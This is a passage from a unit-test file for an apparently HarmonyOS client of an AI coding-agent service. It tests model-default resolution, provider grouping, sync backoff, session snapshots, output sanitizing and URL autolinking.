      const ccModels: Record<string, Object> = {};
      ccModels['pi'] = [ccModel];
      const ccProvider: Record<string, Object> = {};
      ccProvider['id'] = 'provider-cc';
      ccProvider['name'] = 'CC Provider';
      ccProvider['connected'] = true;
      ccProvider['agents'] = ['pi'];
      ccProvider['models'] = ccModels;

      const response: Record<string, Object> = {};
      response['providers'] = [ccProvider, piProvider];
      const options = parseProviderModelOptions(
        response, 'pi', new Map<string, boolean>(), undefined);
      expect(options.length).assertEqual(2);

      const resolved = resolveNewSessionDefaultModel(options, 'pi');
      expect(resolved !== null).assertEqual(true);
      expect(resolved?.id).assertEqual('shared-model');
      // 保留 provider 身份：选中的是标了 pi 的那一行，而不是 sortOrder 更小的 cc 行。
      expect(resolved?.providerId).assertEqual('provider-pi');

      // 没有任何标记时返回 null，由调用方保留当前稳定默认值。
      expect(resolveNewSessionDefaultModel(options, 'codex')).assertEqual(null);
      expect(resolveNewSessionDefaultModel(options, '')).assertEqual(null);
    });

    it('ignoresDisabledAndMalformedNewSessionDefaultMarkers', 0, () => {
      // defaultEnabled=false 的模型不作为默认种子；非法标记整项忽略但不整表失败。
      const disabled: Record<string, Object> = {};
      disabled['id'] = 'disabled-default';
      disabled['newSessionDefault'] = ['pi'];
      disabled['defaultEnabled'] = false;
      const malformed: Record<string, Object> = {};
      malformed['id'] = 'malformed-default';
      malformed['newSessionDefault'] = 'pi';
      const numeric: Record<string, Object> = {};
      numeric['id'] = 'numeric-default';
      numeric['newSessionDefault'] = [7];

      const parsed = parseModelOptions([disabled, malformed, numeric]);
      expect(parsed.length).assertEqual(3);
      expect(resolveNewSessionDefaultModel(parsed, 'pi')).assertEqual(null);

      // 缺省 sortOrder 的已标记模型仍可被选中，并按目录顺序取第一个。
      const first: Record<string, Object> = {};
      first['id'] = 'first-marked';
      first['newSessionDefault'] = ['pi'];
      const second: Record<string, Object> = {};
      second['id'] = 'second-marked';
      second['newSessionDefault'] = ['pi'];
      const marked = parseModelOptions([first, second]);
      expect(resolveNewSessionDefaultModel(marked, 'pi')?.id).assertEqual('first-marked');
    });

    it('parsesSharedComposerModelsForNewAndExistingTasks', 0, () => {
      const fallbackModel: Record<string, Object> = {};
      fallbackModel['id'] = 'gpt-test';
      fallbackModel['displayName'] = 'GPT Test';
      fallbackModel['defaultEffort'] = 'high';
      fallbackModel['supportsFastMode'] = true;
      fallbackModel['efforts'] = ['medium', 'high'];
      const fallback = parseModelOptions([fallbackModel]);
      expect(fallback.length).assertEqual(1);
      expect(fallback[0].label).assertEqual('GPT Test');
      expect(fallback[0].defaultEffort).assertEqual('high');
      expect(fallback[0].supportsFastMode).assertEqual(true);

      const model: Record<string, Object> = {};
      model['id'] = 'gpt-test';
      model['name'] = 'Provider GPT';
      model['defaultEnabled'] = false;
      const models: Record<string, Object> = {};
      models['codex'] = [model];
      const provider: Record<string, Object> = {};
      provider['id'] = 'provider-a';
      provider['name'] = 'Provider A';
      provider['connected'] = true;
      provider['agents'] = ['codex'];
      provider['models'] = models;
      const overrides: Record<string, Object> = {};
      overrides['codex:provider-a:gpt-test'] = false;
      const response: Record<string, Object> = {};
      response['providers'] = [provider];
      response['modelVisibilityOverrides'] = overrides;
      const visibility = parseModelVisibilityOverrides(response);
      expect(parseProviderModelOptions(response, 'codex', visibility, undefined).length).assertEqual(0);
      const selected = parseProviderModelOptions(response, 'codex', visibility,
        { model: 'gpt-test', providerId: 'provider-a' });
      expect(selected.length).assertEqual(1);
      expect(selected[0].providerId).assertEqual('provider-a');
    });

    it('groupsNewAndExistingTaskModelsWithTheSameProviderOrder', 0, () => {
      const first = new ComposerModelOption();
      first.id = 'model-a';
      first.providerId = 'provider-a';
      first.providerName = 'Provider A';
      const second = new ComposerModelOption();
      second.id = 'model-b';
      second.providerId = 'provider-b';
      second.providerName = 'Provider B';
      const third = new ComposerModelOption();
      third.id = 'model-c';
      third.providerId = 'provider-a';
      third.providerName = 'Provider A';

      const groups = groupComposerModelOptions([first, second, third]);
      expect(groups.length).assertEqual(2);
      expect(groups[0].key).assertEqual('provider-a');
      expect(groups[0].name).assertEqual('Provider A');
      expect(groups[0].options.length).assertEqual(2);
      expect(groups[0].options[1].id).assertEqual('model-c');
      expect(groups[1].key).assertEqual('provider-b');
    });

    it('backsOffTaskListAntiEntropyPerDeviceAndResetsAfterSuccess', 0, () => {
      const backoff = new TaskListReconcileBackoff();
      const start = 1_000;
      backoff.report('desktop-a', false, start, 0.5);
      expect(backoff.shouldAttempt('desktop-a', start + TASK_LIST_RECONCILE_INTERVAL_MS - 1))
        .assertEqual(false);
      expect(backoff.shouldAttempt('desktop-b', start)).assertEqual(true);
      expect(backoff.shouldAttempt('desktop-a', start + TASK_LIST_RECONCILE_INTERVAL_MS))
        .assertEqual(true);

      backoff.report('desktop-a', false, start + TASK_LIST_RECONCILE_INTERVAL_MS, 0.5);
      expect(backoff.shouldAttempt('desktop-a', start + TASK_LIST_RECONCILE_INTERVAL_MS * 3 - 1))
        .assertEqual(false);
      backoff.report('desktop-a', true, start + TASK_LIST_RECONCILE_INTERVAL_MS * 3, 0.5);
      expect(backoff.shouldAttempt('desktop-a', start + TASK_LIST_RECONCILE_INTERVAL_MS * 3))
        .assertEqual(true);
    });
  });

  describe('v13Compatibility', () => {
    it('keeps paid models visible but never selects them as defaults', 0, () => {
      const paid: Record<string, Object> = {};
      paid['id'] = 'paid-model';
      paid['displayName'] = 'Paid Model';
      paid['availability'] = 'requires_payment';
      paid['newSessionDefault'] = ['codex'];
      paid['sortOrder'] = 1;
      const free: Record<string, Object> = {};
      free['id'] = 'free-model';
      free['displayName'] = 'Free Model';
      free['newSessionDefault'] = ['codex'];
      free['sortOrder'] = 2;

      const options = parseModelOptions([paid, free]);
      expect(options.length).assertEqual(2);
      expect(options[0].availability).assertEqual('requires_payment');
      expect(resolveNewSessionDefaultModel(options, 'codex')?.id).assertEqual('free-model');
    });

    it('projects runtime model state and preserves it in the task snapshot', 0, () => {
      const baseline: Record<string, Object> = {};
      baseline['agentKind'] = 'codex';
      baseline['model'] = 'gpt-base';
      baseline['fastMode'] = false;
      const effective: Record<string, Object> = {};
      effective['agentKind'] = 'codex';
      effective['model'] = 'gpt-runtime';
      effective['providerId'] = 'openai';
      effective['effort'] = 'high';
      effective['fastMode'] = true;
      const pendingProfile: Record<string, Object> = {};
      pendingProfile['agentKind'] = 'codex';
      pendingProfile['model'] = 'gpt-next';
      pendingProfile['fastMode'] = false;
      const pending: Record<string, Object> = {};
      pending['generation'] = 5;
      pending['source'] = 'queued';
      pending['profile'] = pendingProfile;
      const raw: Record<string, Object> = {};
      raw['id'] = 'runtime-task';
      raw['agentKind'] = 'codex';
      raw['model'] = 'gpt-base';
      raw['status'] = 'active';
      raw['runtimeGeneration'] = 4;
      raw['runtimeBaseline'] = baseline;
      raw['runtimeEffective'] = effective;
      raw['runtimePending'] = pending;
      const parsed = parseSession(raw);
      expect(parsed.runtimeGeneration).assertEqual(4);
      expect(parsed.runtimeBaseline?.model).assertEqual('gpt-base');
      expect(parsed.runtimeBaseline?.providerId).assertEqual('');
      expect(parsed.runtimeEffective?.model).assertEqual('gpt-runtime');
      expect(parsed.runtimeEffective?.fastMode).assertEqual(true);
      expect(parsed.runtimePending?.generation).assertEqual(5);

      const device = new CachedTaskListDevice();
      device.deviceId = 'desktop-runtime';
      device.deviceName = 'Desktop';
      device.sessions = [parsed];
      const serialized = serializeTaskListSnapshot('account-runtime', [device]);
      const restored = parseTaskListSnapshot(serialized ?? '', 'account-runtime');
      expect(restored.length).assertEqual(1);
      expect(restored[0].sessions[0].runtimeEffective?.model).assertEqual('gpt-runtime');
      expect(restored[0].sessions[0].runtimePending?.generation).assertEqual(5);
    });

    it('renders compacted tool output and removes internal output markers', 0, () => {
      const marker: Record<string, Object> = {};
      marker['type'] = 'tool_result_compacted';
      marker['version'] = 1;
      marker['originalBytes'] = 128 * 1024;
      marker['compactedAt'] = 500;
      expect(parseToolResultCompactionMarker(marker)?.originalBytes).assertEqual(128 * 1024);
      expect(formatToolResultCompactionBytes(128 * 1024)).assertEqual('128 KB');
      expect(toolResultCompactionPreview(marker)).assertEqual('工具输出已压缩（原始大小 128 KB）');
      expect(contentPreview(marker)).assertEqual('工具输出已压缩（原始大小 128 KB）');

      const result = new RemoteMessage();
      result.id = 'compacted-result';
      result.role = 'tool_result';
      result.content = marker;
      expect(toolResultHasError(result, 'Read')).assertEqual(false);

      const citation = '\uE200cite\uE202source\uE201';
      expect(sanitizeInternalOutput(`答案${citation}完成`)).assertEqual('答案完成');
      expect(sanitizeInternalOutput('<|eot_id|>')).assertEqual('');
      expect(sanitizeStreamingOutput('<|eot')).assertEqual('');
      expect(sanitizeInternalOutput('The token is <|eot_id|>')).assertEqual('The token is <|eot_id|>');
    });

    it('autolinks bare URLs without swallowing prose punctuation', 0, () => {
      const text = '看 https://example.com/path（说明）。';
      const cursor = text.indexOf('https://');
      expect(findBareHttpAutolinkAt(text, cursor)).assertEqual('https://example.com/path');
      expect(clipBareHttpAutolinkText('https://example.com/path,')).assertEqual('https://example.com/path');
      expect(clipBareHttpAutolinkText('https://en.wikipedia.org/wiki/Foo_(bar)'))
        .assertEqual('https://en.wikipedia.org/wiki/Foo_(bar)');
      expect(findBareHttpAutolinkAt('xhttps://example.com', 1)).assertEqual('');
      const tokens = tokenizeInline(text);
      expect(tokens[1].kind).assertEqual('link');
      expect(tokens[1].value).assertEqual('https://example.com/path');
    });

    it('chooses the latest complete voice dictionary snapshot', 0, () => {
      const raw: Record<string, Object> = {};
      raw['ok'] = true;
      const entry: Record<string, Object> = {};
      entry['text'] = '  Cindy  ';
      entry['frequency'] = 4;
      const alias: Record<string, Object> = {};
      alias['text'] = ' Sindy ';
      alias['count'] = 2;
      entry['aliases'] = [alias];
      raw['entries'] = [entry];
      raw['emittedAt'] = 20;
      const snapshot = parseVoiceDictionarySnapshot(raw);
      expect(snapshot !== null).assertEqual(true);
      expect(snapshot?.entries[0].text).assertEqual('Cindy');
      expect(buildVoiceDictionaryEntryViews(snapshot === null ? [] : [snapshot])[0].aliases[0])
        .assertEqual('Sindy');

      const older = new VoiceDictionarySnapshot();
      older.fetchedAt = 10;
      older.emittedAt = 10;
      const newer = new VoiceDictionarySnapshot();
      newer.fetchedAt = 20;
      newer.emittedAt = 20;
      expect(isFresherVoiceDictionarySnapshot(newer, older)).assertEqual(true);
      expect(isFresherVoiceDictionarySnapshot(older, newer)).assertEqual(false);
    });
  });
}
